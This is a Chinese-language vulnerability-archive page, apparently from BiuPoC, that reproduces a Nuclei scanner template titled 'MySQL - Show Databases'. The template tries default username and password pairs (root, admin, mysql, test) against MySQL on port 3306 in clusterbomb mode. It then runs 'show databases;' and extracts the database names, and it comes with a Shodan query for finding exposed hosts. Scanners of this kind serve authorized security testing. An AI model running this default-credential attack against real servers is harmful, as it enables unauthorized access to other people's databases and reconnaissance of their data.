---
title: 'mysql-show-databases: MySQL - Show Databases'
cve: ''
severity: 高危
type: ''
vendor: oracle
product: mysql
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/javascript/enumeration/mysql/mysql-show-databases.yaml
biupoc_url: https://poc.biu.life/ti/epceDMs2JrF7s0F1X06reOppfhhiU12K23IZ1oLR5JAKiFbnpxidBg8j7F4jtUU6dQfDX7wk0pdGYrun
references:
- https://dev.mysql.com/doc/en/show-databases.html
- https://www.tutorialspoint.com/mysql/mysql_show_databases_statement.htm
- https://www.devart.com/dbforge/mysql/studio/how-to-show-all-database-list-in-mysql.html
- https://www.geeksforgeeks.org/sql/sql-show-databases/
- https://phoenixnap.com/kb/how-to-list-all-databases-mysql
- https://simplebackups.com/blog/how-to-show-all-mysql-databases
- https://oneuptime.com/blog/post/2026-03-31-mysql-list-all-databases/view
- https://dev.mysql.com/doc/refman/8.4/en/database-use.html
- https://www.hostarmada.com/blog/show-databases-guide/
- https://stackoverflow.com/questions/9558029/in-mysql-the-show-databases-command-doesnt-list-all-of-my-databases
---

# mysql-show-databases: MySQL - Show Databases

> 数据来源：[BiuPoC](https://poc.biu.life/ti/epceDMs2JrF7s0F1X06reOppfhhiU12K23IZ1oLR5JAKiFbnpxidBg8j7F4jtUU6dQfDX7wk0pdGYrun) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：mysql
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

No description available.

## PoC

```yaml
id: mysql-show-databases

info:
  name: MySQL - Show Databases
  author: DhiyaneshDk
  severity: high
  reference:
    - https://nmap.org/nsedoc/scripts/mysql-databases.html
  metadata:
    verified: true
    max-request: 16
    shodan-query: "port:3306"
  tags: js,mysql,network,enum,discovery
javascript:
  - pre-condition: |
      isPortOpen(Host,Port);
    code: |
      let m = require('nuclei/mysql');
      let c = m.MySQLClient();
      let response = c.ExecuteQuery(Host,Port,User,Pass,Query);
      Export(response);

    args:
      Host: "{{Host}}"
      Port: "3306"
      Query: "show databases;"
      User: "{{usernames}}"
      Pass: "{{passwords}}"

    payloads:
      usernames:
        - root
        - admin
        - mysql
        - test
      passwords:
        - root
        - admin
        - mysql
        - test
    attack: clusterbomb

    stop-at-first-match: true
    matchers:
      - type: dsl
        dsl:
          - "success == true"

    extractors:
      - type: json
        part: response
        json:
          - .Rows[] | .Database
# digest: 490a0046304402200fe5194427a8c1723c44696c2059ce20b309b969d2cf4bd0931d538244188298022014e36110a0a463055152178845695186774e4c2234b15506693571d299a94621:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_mysql-show-databases-mysql-show-databases.yaml`](../../pocs/2025/2025_mysql-show-databases-mysql-show-databases.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/javascript/enumeration/mysql/mysql-show-databases.yaml
- https://dev.mysql.com/doc/en/show-databases.html
- https://www.tutorialspoint.com/mysql/mysql_show_databases_statement.htm
- https://www.devart.com/dbforge/mysql/studio/how-to-show-all-database-list-in-mysql.html
- https://www.geeksforgeeks.org/sql/sql-show-databases/
- https://phoenixnap.com/kb/how-to-list-all-databases-mysql
- https://simplebackups.com/blog/how-to-show-all-mysql-databases
- https://oneuptime.com/blog/post/2026-03-31-mysql-list-all-databases/view
- https://dev.mysql.com/doc/refman/8.4/en/database-use.html
- https://www.hostarmada.com/blog/show-databases-guide/
- https://stackoverflow.com/questions/9558029/in-mysql-the-show-databases-command-doesnt-list-all-of-my-databases
